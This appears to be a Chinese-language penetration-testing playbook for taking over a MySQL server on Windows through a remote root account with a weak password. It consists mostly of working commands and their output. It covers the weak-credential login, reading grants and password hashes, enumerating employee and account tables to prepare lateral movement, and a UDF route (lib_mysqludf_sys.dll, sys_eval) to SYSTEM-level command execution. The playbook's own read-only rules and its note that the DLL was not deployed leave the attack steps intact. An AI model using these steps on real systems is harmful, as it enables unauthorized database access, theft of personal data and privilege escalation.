# MySQL root@'%' 远程弱口令 → DBA 全权（Windows 场景）

## 0. 前置条件
- 能路由到目标 `<DB_IP>:3306`（实测起点：同内网 Windows 主机，经 SOCKS5 派生 TCP 转发；不要从公网直接扫）。
- 目标 MySQL 存在 `root@'%'` 且口令为字典弱口令（本例为最常见的 10 位字典词，值见 finding/task 记录）。
- 与「本机入口」的关系：同一实例可能同时存在 `root@localhost` 空口令。远程连不上时不要判死，回到 DB 主机本机试（见 kb: mysql-root-localhost-empty-pass-phpcli-bizdb-dump）。

## 1. 最小验证（只读）
```bash
mysql -h <DB_IP> -P 3306 -uroot -p'<WEAK_PASS>' --connect-timeout=8 \
  -e "select version(),current_user(),@@hostname,@@secure_file_priv,@@plugin_dir; show grants;"
```

pymysql 等价（无客户端时）：
```bash
python3 -c "import pymysql
c=pymysql.connect(host='<DB_IP>',port=3306,user='root',password='<WEAK_PASS>',connect_timeout=8)
cur=c.cursor()
cur.execute('select version(),current_user(),@@hostname,@@secure_file_priv,@@plugin_dir')
print(cur.fetchone())
cur.execute('show grants'); print(cur.fetchall())"
```

**阳性回显（本次实测形态）**
```
('5.7.17', 'root@%', 'srvaplic03', 'NULL', 'C:\\mysql\\lib\\plugin\\')
[("GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION",)]
```
判定：`CURRENT_USER()=root@%` 且 grants 含 `ALL PRIVILEGES ... WITH GRANT OPTION` → DBA 全权。

## 2. 账号落地核实
```sql
SELECT user,host,plugin,authentication_string FROM mysql.user WHERE user='root';
SELECT CURRENT_USER(), USER();
SELECT @@version_compile_os, @@basedir, @@datadir;
```
`authentication_string` 为 `*` + 41 位哈希，可离线比字典确认弱口令来源；也可作为「哪些网段/账号」的证据。

## 3. 枚举面（只读）
```sql
SHOW DATABASES;
SHOW TABLES FROM <biz_db>;
SELECT COUNT(*) FROM <biz_db>.users;              -- 员工主档
SELECT COUNT(*) FROM <biz_db>.usuarios_sistemas;  -- 员工↔业务系统账号映射
SELECT COUNT(*) FROM <biz_db>.sistemas;           -- 业务系统字典
```
本次实测规模（用于判断影响面，不含任何 PII）：`users=174`、`usuarios_sistemas=631`、`sistemas=20`；另一调度库 `interfaces.pasos=611`、`transferencias=219`、`usuarios=91`、`users=3`；可见库 `autogestion / interfaces / moodle / inventario / higrometro`。
拿到 `usuarios_sistemas` 的「员工 → 各系统账号名」映射后，可直接驱动跨系统改密/解锁动作，属于横向移动的关键索引。

> 纪律：DBA 权限意味着可以随时 `DROP DATABASE`。取证阶段只允许 `SELECT/SHOW`，绝不 `UPDATE/INSERT/DELETE/DDL`；导出的 PII 必须脱敏。

## 4. 提 SYSTEM 的前置（UDF 路线，默认不执行）
```cmd
sc qc MySQL
:: NOMBRE_INICIO_SERVICIO : LocalSystem

icacls C:\mysql\lib\plugin
:: BUILTIN\Usuarios:(I)(CI)(AD)(WD)
```
- 服务身份为 LocalSystem：MySQL 进程本身即 SYSTEM，UDF 执行命令继承该身份。
- plugin 目录对普通用户组可写：可以向 `plugin_dir` 写入 `lib_mysqludf_sys.dll`（或用 `echo >` 先证明可写）。
- 后续经典路径：`CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.dll';` → `SELECT sys_eval('whoami');`
- **未执行**：本次只验证了「服务身份 + 目录可写 + 写测试文件成功」这三个前置条件，未投放 DLL。要执行需单独授权，且属于写操作与提权动作。

## 5. 失败判据
| 现象 | 原因 / 处置 |
|---|---|
| `ERROR 1045 Access denied` | 口令错，或该源 IP 命中的不是 root@'%'；先 `SELECT user,host FROM mysql.user` 只能在已登录时做 |
| `Host 'x.x.x.x' is not allowed to connect` | 只允许特定网段/localhost。换源 IP，或改走 DB 主机本机入口（root@localhost 空口令） |
| `Plugin ... cannot be loaded` / 认证握手失败 | 5.7 默认 mysql_native_password；8.x caching_sha2_password 需新版客户端 |
| `@@secure_file_priv` 非 NULL | `INTO OUTFILE` 受限，改用其他落文件手段或 UDF |
| `icacls` 显示仅 Administrators 可写 | UDF 路线不成立，转服务配置/计划任务等其他提权面 |
| 远程 3306 不通但主机存活 | 可能只监听 127.0.0.1；不要据此判死，回头走本机命令执行 |

## 6. 与本靶其余链路的衔接
- 本机入口：`root@localhost` 空口令 + PHP CLI（kb: mysql-root-localhost-empty-pass-phpcli-bizdb-dump）——适用于已有命令执行但远程 3306 不通的场景。
- 应用层凭据：接口调度站 `globales.php` 常以明文硬编码同一套 MySQL 凭据（kb: interfaces-globales-hardcoded-mysql-sftp-cred-smb-read），可交叉验证。
- 数据库内容 → 员工/账号映射 → 各业务系统登录面，是后续口令审计与横向的索引来源。